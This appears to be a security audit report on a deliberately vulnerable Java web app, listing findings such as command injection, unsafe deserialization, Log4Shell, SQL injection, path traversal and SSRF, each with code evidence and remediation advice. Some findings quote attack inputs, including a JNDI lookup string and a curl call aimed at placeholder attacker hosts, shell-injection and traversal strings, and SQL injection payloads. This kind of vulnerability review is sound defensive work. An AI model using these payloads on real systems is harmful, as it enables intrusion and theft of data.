
## src/main/java/org/joychou/RMI/Server.java

### [MEDIUM] Unauthenticated RMI service exported and published on default registry port 1099
- **File**: `src/main/java/org/joychou/RMI/Server.java:20`
- **CWE**: CWE-284
- **Evidence**:
```
Server obj = new Server();
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The server exports its remote object and publishes it to the default RMI registry on port 1099 with no authentication, authorization, or access control. The registry binds on all interfaces by default, so any network-reachable client can enumerate the registry (`lookup("Hello")`) and invoke every method exposed on the `Hello` interface. For a service that performs privileged or sensitive work, this is an unauthenticated entry point into server functionality. Unlike HTTP services, RMI exposes the full exported interface to anyone who can reach port 1099 — there is no request-level authentication, rate limiting, or sandboxing, and no `SecurityManager` is installed to constrain what exported methods can do. The server should bind only to trusted interfaces (or not bind at all), require authentication/authorization (e.g., signed/authenticated registry, JAAS, or a secured transport), and avoid publishing the remote object on a default, publicly reachable port.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] Shell command injection via `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
```
- **Explanation**: The `filepath` request parameter is concatenated directly into a shell command string passed to `sh -c`. Any shell metacharacters (`;`, `|`, `&&`, backticks, `$(...)`) in the parameter are interpreted by the shell, so an attacker can execute arbitrary commands as the application process (e.g. the documented pattern `?filepath=/tmp;<cmd>`). This yields full remote code execution, data theft (e.g. reading `/etc/passwd`), and further lateral movement.

### [CRITICAL] Shell command injection via attacker-controlled `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```
String host = request.getHeader("host");
logger.info(host);
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The `Host` request header is client-controlled (Spring does not validate it against an allowlist). The attacker controls the `host` value, which is concatenated into a `sh -c` string, giving the same shell-injection primitive as the `filepath` endpoint — arbitrary command execution on the server. In addition, because the command is `curl <host>`, an unvalidated attacker-controlled value makes the server issue outbound requests to arbitrary internal/external hosts (SSRF), leaking internal service responses.

### [MEDIUM] Filtered input still embedded in a shell string (`/codeinject/sec`)
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:57`
- **CWE**: CWE-78
- **Evidence**:
```
String filterFilePath = SecurityUtil.cmdFilter(filepath);
if (null == filterFilePath) {
    return "Bad boy. I got u.";
}
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filterFilePath};
```
- **Explanation**: Even after `SecurityUtil.cmdFilter`, the (filtered) value is concatenated into a shell command passed to `sh -c`. The endpoint's safety depends entirely on the filter; any bypass (missed metacharacters, case/encoding variants, alternate separators such as `\n`, `$(...)`, backticks, or un-filtered components in the input) re-enables shell injection. It is not safe to pass residual attacker input through a shell string; the fix is to parameterize the process invocation (e.g. `new String[]{"ls", "-la", filepath}` with no shell) or to use a strict allowlist and never `sh -c`. Security posture cannot be confirmed without reviewing `SecurityUtil.cmdFilter`; until proven sound, treat this as injectable.

**Remediation (applies to all three)**: remove the shell entirely — e.g. `new ProcessBuilder("ls", "-la", safePath)` or a validated allowlist plus absolute-path normalization — do not interpolate input into `sh -c`, validate/normalize `filepath` and reject any input with shell control characters, and block/normalize the `Host` header for outbound use.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] Reflected Origin with Credentialed CORS (`Access-Control-Allow-Origin` echoed + `Allow-Credentials: true`)
- **File**: `src/main/java/org/joychou/controller/Cors.java:28`
- **CWE**: CWE-942
- **Evidence**:
```java
String origin = request.getHeader("origin");
response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
```
- **Explanation**: The `/cors/vuln/origin` endpoint reflects whatever `Origin` header the browser sends into `Access-Control-Allow-Origin` and simultaneously enables credential-bearing cross-origin requests. Any attacker-controlled page (e.g. `https://evil.example`) can issue a credentialed `fetch`/`XMLHttpRequest` to this endpoint with cookies/session tokens, and the browser will allow the attacker script to read the response because the server explicitly grants the requester's origin with `Access-Control-Allow-Credentials: true`. This is the textbook credentialed-CORS bypass — the intended whitelist is entirely unenforced here, since the origin is never validated against any allow-list before being written to the response header. Impact: any website the victim visits can silently read responses from credentialed endpoints in this application (session-bound data responses, and this endpoint's `info` payload). The endpoint is explicitly labeled `/vuln/...`, but it is exposed and reachable as-shipped. The correct fix is to validate the `Origin` against an allow-list (or deny it) before setting `Access-Control-Allow-Origin`, and never reflect an unvalidated origin while credentials are enabled.

No vulnerability is present in the remaining endpoints with evidence available in this file — the `/vuln/setHeader` (`*` origin with no credentials) and `/sec/checkOrigin` (whitelist-gated reflection) patterns do not leak data as-is, and the `@GetMapping("*")`/`@RequestMapping` mapping in `vuls3` carries no security impact.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Unauthenticated Java object deserialization from cookie (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:49`
- **CWE**: CWE-502
- **Evidence**:
```
ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
in.close();
```
- **Explanation**: The `/rememberMe/vuln` endpoint reads the value of the `REMEMBER_ME_COOKIE` cookie, Base64-decodes it, and passes the raw bytes straight into `ObjectInputStream.readObject()` with no allowlist, filter, or integrity check. Any unauthenticated remote attacker can supply a Base64-encoded Java serialization payload (e.g., a ysoserial CommonsCollections gadget as shown in the javadoc) via the cookie, and the server fully instantiates the attacker's object graph, leading to remote code execution (e.g., via `InvokerTransformer`). This is a critical, unauthenticated deserialization RCE.

### [CRITICAL] Jackson polymorphic deserialization of untrusted input with default typing enabled (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:91`
- **CWE**: CWE-502
- **Evidence**:
```
ObjectMapper mapper = new ObjectMapper();
mapper.enableDefaultTyping();
try {
    Object obj = mapper.readValue(payload, Object.class);
    mapper.writeValueAsString(obj);
```
- **Explanation**: The unauthenticated `/jackson` endpoint constructs an `ObjectMapper` with `enableDefaultTyping()` and deserializes attacker-controlled request parameter `payload` into an `Object`. With default typing, the JSON can specify arbitrary classes (including gadget classes present on the classpath), so a crafted payload forces the server to instantiate attacker-selected objects — a deserialization attack that can lead to RCE or worse. De-facto this is equivalent to unrestricted deserialization of remote input.

### [HIGH] Blacklist-based deserialization filtering is not an effective control
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76`
- **CWE**: CWE-16 / CWE-502
- **Evidence**:
```
AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
```
- **Explanation**: The `/rememberMe/security` endpoint tries to "secure" deserialization by throwing `InvalidClassException` via an `AntObjectInputStream` that applies a blacklist of dangerous classes. Blacklist filtering by class name is fundamentally bypassable (new/unknown gadget classes, subclasses, alternate gadget chains, subclass-of-listed-class bypasses) and provides no cryptographic integrity or allowlist guarantee. Gadget chains not on the blacklist still execute, so this does not meaningfully protect against the same attack as the `/rememberMe/vuln` flaw. Only a proper allowlist (or removing the deserialization entirely) is reliable; the comment in the file itself discloses this is only a partial check.

### [MEDIUM] Unauthenticated deserialization endpoints with no authorization or CSRF protection
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:36`
- **CWE**: CWE-306
- **Evidence**:
```
@RequestMapping("/rememberMe/vuln")
public String rememberMeVul(HttpServletRequest request)
```
- **Explanation**: None of the three mappings (`/rememberMe/vuln`, `/rememberMe/security`, `/jackson`) declare any authentication, role check, CSRF token, or method restriction. Every request — cross-site or direct — is processed and reaches the dangerous deserialization code paths, making exploitation trivial to trigger remotely (including via a cross-origin form/fetch that sets the cookie).

### [LOW] Exception stack trace / error details exposed and printed to server logs and responses
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:96`
- **CWE**: CWE-209
- **Evidence**:
```
} catch (IOException e) {
    e.printStackTrace();
}
```
(and in the `/rememberMe/security` path the exception message is returned to the client: `return e.toString();`)
- **Explanation**: The Jackson endpoint prints full exception stack traces and the blacklist endpoint echoes the raw exception string to the HTTP caller, leaking internal class/path details (the `InvalidClassException` message discloses the blocked class list behavior and internal structure). This aids reconnaissance and attack-chain construction, though it is a minor information-disclosure issue on top of the critical deserialization flaws.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Untrusted data deserialized with Fastjson gadget-enabled parser → arbitrary code execution

- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```java
try {
    // 将post提交的string转换为json
    JSONObject ob = JSON.parseObject(params);
    return ob.get("name").toString();
} catch (Exception e) {
    return e.toString();
}
```
and the exploit payload embedded in the same file:
```java
public static void main(String[] args) {
    // Open calc in mac
    String payload = "{\"@type\":\"com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl\", \"_bytecodes\": [...], \"_name\": \"lightless\", ...}";
    JSON.parseObject(payload, Feature.SupportNonPublicField);
}
```
- **Explanation**: The `/fastjson/deserialize` endpoint takes the entire raw request body from the attacker (`@RequestBody String params`) and feeds it to `JSON.parseObject(params)` with no type whitelisting or feature restrictions. With Alibaba Fastjson in its default/autotype-permissive mode (and the presence of the well-known `TemplatesImpl`/`_bytecodes` gadget chain demonstrated in `main`), a crafted JSON body containing `@type` pointing to a gadget class (e.g., `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl`) triggers server-side code execution during deserialization — e.g., executing arbitrary commands via the payload that opens the calculator shown in `main`. Because any client can `POST` to this endpoint, an unauthenticated attacker can achieve remote code execution on the host with the application's privileges. The same insecure parsing pattern should be treated as exploitable regardless of whether the main-method gadget needs a non-public-field feature.

### [LOW] Exception messages reflected to the caller

- **File**: `src/main/java/org/joychou/controller/Fastjson.java:26`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
    return e.toString();
}
```
- **Explanation**: The exception class name and message are returned verbatim in the HTTP response body. Attackers can use this to probe internal class names, parameter parsing behavior, and construct chains toward the underlying deserialization flaw above, aiding exploitation and debugging. Errors should be logged server-side with a generic client-facing error instead.

## src/main/java/org/joychou/controller/FileUpload.java

### [CRITICAL] Path traversal + unrestricted file upload in `singleFileUpload`
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22 (Path Traversal) / CWE-434 (Unrestricted File Upload)
- **Evidence**:
```
byte[] bytes = file.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The attacker-controlled `Original-filename` is concatenated directly onto the upload directory with no sanitization and no extension/MIME/content validation. A request with `filename="../../evil.jsp"` (or any path) resolves to any location writable by the app user (e.g. `/tmp/../../config/evil`), and the attacker's raw bytes are written there. This is arbitrary file write with no restrictions — e.g., dropping a webshell, overwriting application config, or planting files in cron/web directories. There is also no empty/extension check on the content at all, so any file type can be written.

### [HIGH] Path traversal → arbitrary file write in `uploadPicture`
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:144`
- **CWE**: CWE-22
- **Evidence**:
```
byte[] bytes = multifile.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The suffix whitelist (`.jpg`, `.png`, ...) and image-content check validate only the extension and the bytes, but not the destination path. A filename such as `../../evil.jpg` passes the suffix check (`lastIndexOf(".")` → `.jpg`) and the image check, yet `Paths.get("/tmp/../../evil.jpg")` writes the attacker's image bytes outside `/tmp` (e.g. overwriting an arbitrary existing `.jpg` file anywhere the app user can write). Note the delete-on-error path (`filePath`, line 92) has the same traversal and is used for deletion, see next finding.

### [HIGH] Path traversal → arbitrary file deletion in `uploadPicture`
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:107`
- **CWE**: CWE-22
- **Evidence**:
```
String filePath = UPLOADED_FOLDER + fileName;
...
if (!suffixFlag) {
    logger.error("[-] Suffix error: " + Suffix);
    deleteFile(filePath);
    return "Upload failed. Illeagl picture.";
}
...
if (!isImageFlag) {
    logger.error("[-] File is not Image");
    deleteFile(filePath);
    return "Upload failed. Illeagl picture.";
}
```
- **Explanation**: `filePath` is `/tmp/` concatenated with the raw client filename and is passed to `deleteFile()` on the failure paths (suffix rejection at line 107, MIME rejection at line 125, image-check failure at line 136) with no path validation. A filename like `../../etc/whatever.txt` (or `../../some.jpg` with a non-image payload, which passes the whitelist then fails the image check) causes `File.delete()` to remove an arbitrary file that exists and is writable by the app. This destroys data/configs the app user owns — e.g., overwriting a config or system file.

### [LOW] Shared mutable static `randomFilePath` across concurrent requests
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:36`
- **CWE**: CWE-362 (Concurrent Execution / Race Condition)
- **Evidence**:
```
private static String randomFilePath = "";
```
- **Explanation**: `convert()` stores the temp file path in a static field, and `uploadPicture()` then deletes `randomFilePath` (line 132) and reads it via `isImage()`. With concurrent uploads, request A's `randomFilePath` is overwritten by request B, so request A can delete request B's temp file or validate the wrong file, causing intermittent failures and deletion of another request's temporary file. Low impact but real concurrency flaw.

### [LOW] Unhandled exception → 500/DoS on missing filename extension
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:90`
- **CWE**: CWE-20 (Improper Input Validation)
- **Evidence**:
```
String fileName = multifile.getOriginalFilename();
String Suffix = fileName.substring(fileName.lastIndexOf(".")); // 获取文件后缀名
```
- **Explanation**: `getOriginalFilename()` can be null (missing multipart filename) or contain no `.`; `lastIndexOf(".")` then returns `-1`, and `substring(-1)` throws `StringIndexOutOfBoundsException` (also in `convert()`, line 176). Unhandled, this surfaces a 500/stack trace per request — a minor denial-of-service/error-handling weakness.

## src/main/java/org/joychou/controller/Jwt.java

### [HIGH] Session JWT cookie not marked HttpOnly
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40`
- **CWE**: CWE-1004 (Sensitive Cookie Without `HttpOnly`)
- **Evidence**:
```java
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The authenticated JWT (`USER_COOKIE`) is stored in a cookie that never calls `cookie.setHttpOnly(true)`. Any JavaScript running in the application's origin (e.g., via a reflected/stored XSS in the web frontend, or a compromised third-party script) can read the token with `document.cookie` and exfiltrate it, then reuse it outside the browser to impersonate the user for the full 24-hour lifetime (maxAge 86400). This defeats the cookie-based session protection and turns any XSS into account takeover. Fix by setting `cookie.setHttpOnly(true)` (and preferably using `Set-Cookie: ...; HttpOnly; SameSite=Lax; Secure` via `response.addHeader`).

### [MEDIUM] Session cookie missing SameSite attribute
- **File**: `src/main/java/org/joychou/controller/Jwt.java:42`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```java
cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The cookie is sent with no `SameSite` attribute. The browser's default varies by version/deployment (and defaults to `None` semantics for older clients), so the authenticated JWT cookie can be attached to cross-site requests from attacker-controlled origins. Any state-changing endpoint protected by this cookie is therefore exposed to CSRF for affected clients. Fix by adding an explicit `SameSite` attribute (e.g., `SameSite=Lax` or `Strict`) — e.g., via `response.setHeader("Set-Cookie", ...)` or the Jakarta Cookie API — in addition to the existing `Secure` flag.

_No other issues found; no hardcoded secrets or injection points are visible in this file itself._

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Unsanitized user input passed to Log4j logger (JNDI injection / Log4Shell)
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-917 (Improper Neutralization of Special Elements Used in an Expression Language Context) / CWE-502
- **Evidence**:
```java
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The `token` request parameter is used unchecked as the log message. With a Log4j 2.x release vulnerable to CVE-2021-44228 (e.g., <2.17.1), the message is evaluated for lookups before/during logging, so an attacker can send `GET /log4j?token=${jndi:ldap://attacker-host:1389/payload}` and trigger a server-side JNDI lookup to an attacker-controlled LDAP/RMI/DNS server, leading to remote code execution / data exfiltration. No input validation, escaping, or sanitization is applied to `token`. The fix is to use a patched Log4j version and/or not pass untrusted input as a log message; the PoC in `main()` (line 25-26) confirms this is the intended attack vector.

## src/main/java/org/joychou/controller/PathTraversal.java

### [CRITICAL] Unauthenticated arbitrary file read via `/path_traversal/vul` (path traversal)
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:24`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
...
private String getImgBase64(String imgFile) throws IOException {
    File f = new File(imgFile);
    if (f.exists() && !f.isDirectory()) {
        byte[] data = Files.readAllBytes(Paths.get(imgFile));
        return new String(Base64.encodeBase64(data));
    } else {
        return "File doesn't exist or is not a file.";
    }
}
```
- **Explanation**: The `filepath` request parameter is concatenated into a `File`/`Paths.get()` with no validation, canonicalization, or restriction to an allowed base directory. Any unauthenticated client can supply an absolute path or `..` traversal sequence (as shown in the example `?filepath=../../../../../etc/passwd`) and receive the file contents base64-encoded in the HTTP response. This enables reading arbitrary files readable by the application process (e.g., `/etc/passwd`, application secrets, keys, configuration, `pom.xml`, `.env`, `application.yml` with credentials). Symlinks are also followed since no canonical-path check is performed. Contrast with the `/path_traversal/sec` variant, which at least applies `SecurityUtil.pathFilter`; the `/vul` endpoint bypasses that protection entirely.

_No vulnerabilities found._

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Unauthenticated expression-language code execution in `/vuln1`
- **File**: `src/main/java/org/joychou/controller/QLExpress.java`:26
- **CWE**: CWE-94 (Improper Control of Generation of Code / Code Injection)
- **Evidence**:
```java
@RequestMapping("/vuln1")
public String vuln1(HttpServletRequest req) throws Exception{
    String express = WebUtils.getRequestBody(req);
    System.out.println(express);
    ExpressRunner runner = new ExpressRunner();
    DefaultContext<String, Object> context = new DefaultContext<String, Object>();
    Object r = runner.execute(express, context, null, true, false);
    System.out.println(r);
    return r.toString();
}
```
- **Explanation**: The endpoint takes the raw HTTP request body and passes it directly to `ExpressRunner.execute()` with no allowlist, no sandbox restrictions, and no authentication/authorization checks. An unauthenticated remote attacker who can reach this route (which is exposed via `@RestController` mapping) controls the expression evaluated server-side. The in-file comment illustrates the intended impact: evaluating an expression that constructs a URLClassLoader from a remote URL and loads/instantiates a class. A crafted expression can execute arbitrary code in the application JVM (e.g., retrieving secrets, modifying files, pivoting to internal networks), and the result is returned in the response body. This is a pre-auth remote code execution primitive and must be removed or replaced with a restricted execution path (like the `/sec` variant) before any exposure.

No other vulnerabilities found.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] Arbitrary command execution via `Runtime.exec()`
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```
@GetMapping("/runtime/exec")
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    StringBuilder sb = new StringBuilder();

    try {
        Process p = run.exec(cmd);
```
- **Explanation**: Any unauthenticated HTTP GET to `/rce/runtime/exec?cmd=<anything>` passes the attacker-controlled string straight to `Runtime.exec()`, executing arbitrary commands on the server host (e.g., `cmd=id`, `cmd=cat /etc/passwd`). The endpoint is unauthenticated and there is no input validation or allowlisting, so this yields full remote command execution.

### [CRITICAL] Arbitrary command execution via `ProcessBuilder` / `/bin/sh -c`
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
Process p = processBuilder.start();
```
- **Explanation**: The `cmd` query parameter is interpolated directly into a `/bin/sh -c` invocation. An unauthenticated client hitting `/rce/ProcessBuilder?cmd=<payload>` achieves shell command execution with the application's privileges, with no validation or authentication.

### [CRITICAL] Remote code execution via Nashorn `load()` of attacker-controlled URL
- **File**: `src/main/java/org/joychou/controller/Rce.java:99`
- **CWE**: CWE-94
- **Evidence**:
```
ScriptEngine engine = new ScriptEngineManager().getEngineByName("js");
Bindings bindings = engine.getBindings(ScriptContext.ENGINE_SCOPE);
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` parameter is embedded into a Nashorn `load("...")` statement. Nashorn `load()` fetches and executes attacker-supplied JavaScript (including arbitrary `java.lang.Runtime` calls, per the documented POC), giving remote code execution without authentication. Additionally, `jsurl` can point at internal services, enabling SSRF. The naive string interpolation also allows JS injection by breaking out of the string literal (e.g., `jsurl=");evil();//`), so arbitrary JS can be evaluated inline even without an external host.

### [CRITICAL] Unsafe SnakeYAML deserialization leading to arbitrary code execution
- **File**: `src/main/java/org/joychou/controller/Rce.java:112`
- **CWE**: CWE-502
- **Evidence**:
```
@GetMapping("/vuln/yarm")
public void yarm(String content) {
    Yaml y = new Yaml();
    y.load(content);
}
```
- **Explanation**: `new Yaml()` (without a `SafeConstructor`) uses the full/unsafe constructor in SnakeYAML, so attacker-supplied YAML can instantiate arbitrary classes and trigger initialization/finalizer gadgets (e.g., the documented `!!javax.script.ScriptEngineManager` / `URLClassLoader` payload with a remote-loaded JAR). An unauthenticated GET to `/rce/vuln/yarm?content=<payload>` triggers this, yielding remote code execution. (Note the sibling endpoint `/sec/yarm` correctly uses `SafeConstructor`.)

### [CRITICAL] Arbitrary code execution via `GroovyShell.evaluate()`
- **File**: `src/main/java/org/joychou/controller/Rce.java:129`
- **CWE**: CWE-94
- **Evidence**:
```
@GetMapping("groovy")
public void groovyshell(String content) {
    GroovyShell groovyShell = new GroovyShell();
    groovyShell.evaluate(content);
}
```
- **Explanation**: The `content` query parameter is evaluated as Groovy code by a fresh `GroovyShell` with no sandboxing, script approval, or input filtering. Any unauthenticated client can execute arbitrary Groovy/Java code (e.g., `content="open -a Calculator".execute()` or `['curl','attacker.tld'].execute()`), achieving remote code execution with the application's privileges.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL injection via string concatenation (JDBC `Statement`)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```java
Statement statement = con.createStatement();
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: `username` is a raw `@RequestParam` value (e.g. `joychou' or '1'='1`) concatenated into the SQL sent to `createStatement().executeQuery()`. Any unauthenticated caller can read the whole `users` table, including passwords, via this endpoint.

### [CRITICAL] SQL injection despite `PreparedStatement` (misused)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```java
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);

logger.info(st.toString());
ResultSet rs = st.executeQuery();
```
- **Explanation**: The SQL is still built by concatenating attacker input; `prepareStatement()` only prevents injection when the user input is bound via `?` placeholders (as in `/jdbc/sec`). Here the payload (e.g. `joychou' or 'a'='a`) is embedded in the query string itself, so the endpoint is fully injectable — same impact as the `Statement` path.

### [CRITICAL] SQL injection via MyBatis vuln endpoint (vuln01)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:182`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/vuln01")
public List<User> mybatisVuln01(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln01(username);
}
```
- **Explanation**: The endpoint javadoc/example (`/sqli/mybatis/vuln01?username=joychou' or '1'='1` → `select * from users where username = 'joychou' or '1'='1'`) documents that attacker input is spliced into the mapper's SQL. Unauthenticated users can enumerate/dump the `users` table. (Injection point is in `UserMapper`/XML not shown, but the exposed endpoint and documented payload make this exploitable end-to-end.)

### [CRITICAL] SQL injection via MyBatis LIKE pattern (vuln02)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:192`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/vuln02")
public List<User> mybatisVuln02(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln02(username);
}
```
- **Explanation**: Documented payload `joychou' or '1'='1` yields `select * from users where username like '%joychou' or '1'='1%'`. Attacker input breaks out of the LIKE clause and discloses all rows/passwords. (Injection point is in the mapper, not shown.)

### [HIGH] SQL injection via MyBatis ORDER BY (vuln03)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:202`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/orderby/vuln03")
public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
    return userMapper.findByUserNameVuln03(sort);
}
```
- **Explanation**: Documented payload `sort=id desc--` yields `select * from users order by id desc-- asc`. Attacker controls the ORDER BY clause, allowing arbitrary SQL in the ordering context (data extraction/tampering depending on mapper). Note this endpoint is directly reachable and unauthenticated.

### [HIGH] Sensitive data disclosure — passwords returned in API responses
- **File**: `src/main/java/org/joychou/controller/SQLI.java:70`
- **CWE**: CWE-200
- **Evidence**:
```java
String res_name = rs.getString("username");
String res_pwd = rs.getString("password");
String info = String.format("%s: %s\n", res_name, res_pwd);
result.append(info);
```
- **Explanation**: Both JDBC vuln endpoints (and the MyBatis endpoints, which serialize full `User` objects including the `password` field) return plaintext usernames and passwords in the HTTP response to any unauthenticated caller. Combined with the injection flaws, an attacker can exfiltrate the entire credential store with no authorization at all.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] Unauthenticated arbitrary-URL fetch with local file read via `/openStream`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118`
- **CWE**: CWE-918
- **Evidence**:
```java
public void openStream(@RequestParam String url, HttpServletResponse response) throws IOException {
    ...
    URL u = new URL(url);
    ...
    inputStream = u.openStream(); // send request
    outputStream = response.getOutputStream();
    while ((length = inputStream.read(bytes)) > 0) {
        outputStream.write(bytes, 0, length);
    }
```
- **Explanation**: Any unauthenticated caller can pass any URL, including `file:///etc/passwd`, `ftp://`, or internal `http://`/`https://` addresses, and the response body is streamed back to the attacker. No protocol allow-list, no IP/host filtering, and no SSRF hook is applied on this path. This yields arbitrary local file disclosure and full internal network reachability.

### [CRITICAL] Unauthenticated SSRF with file-protocol access via `/urlConnection/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44`
- **CWE**: CWE-918
- **Evidence**:
```java
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The endpoint passes the user-supplied `url` directly to the URL connection helper with no validation. The Javadoc itself documents `file:///etc/passwd`. The response is returned verbatim, so an attacker reads local files (and hits internal services) over GET/POST.

### [HIGH] SSRF via `/HttpURLConnection/vuln` with no protocol/host filtering
- **File**: `src/main/java/org/joychou/controller/SSRF.java:87`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/HttpURLConnection/vuln")
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
```
- **Explanation**: The raw user-supplied URL is fetched and the result returned. There is no allow-list of protocols or hosts and no SSRF hook, so the server is used as an HTTP client toward internal networks (and non-HTTP protocols/schemes supported by `HttpURLConnection`).

### [HIGH] SSRF via `/HttpSyncClients/vuln` with no protocol/host filtering
- **File**: `src/main/java/org/joychou/controller/SSRF.java:265`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/HttpSyncClients/vuln")
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: Same pattern — arbitrary user-controlled URL is fetched by the server and the result returned, with no scheme validation or destination filtering, enabling server-side request forgery into internal systems.

### [HIGH] SSRF via unguarded `/restTemplate/vuln1` and `/restTemplate/vuln2`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:277`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/restTemplate/vuln1")
public String RestTemplateUrlBanRedirects(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttpBanRedirects(url, headers);
}

@GetMapping("/restTemplate/vuln2")
public String RestTemplateUrl(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: Neither endpoint validates the `url` before making a server-side request. `/restTemplate/vuln2` follows redirects by default; both return the remote response body. This is a classic open-redirection-to-internal-network / internal-URL SSRF primitive usable by any unauthenticated caller.

### [HIGH] SSRF via unguarded `/hutool/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:298`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/hutool/vuln")
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: `HttpUtil.get(url)` performs an unauthenticated, redirect-following server-side GET to an attacker-controlled URL and returns the response body, enabling SSRF to internal services and metadata endpoints.

### [HIGH] DNS-rebind / redirect-bypass SSRF and JVM-wide state mutation via `/dnsrebind/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/dnsrebind/vuln")
public String DnsRebind(String url) {
    java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
    if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
        return "Dangerous url";
    }
    return HttpUtil.get(url);
}
```
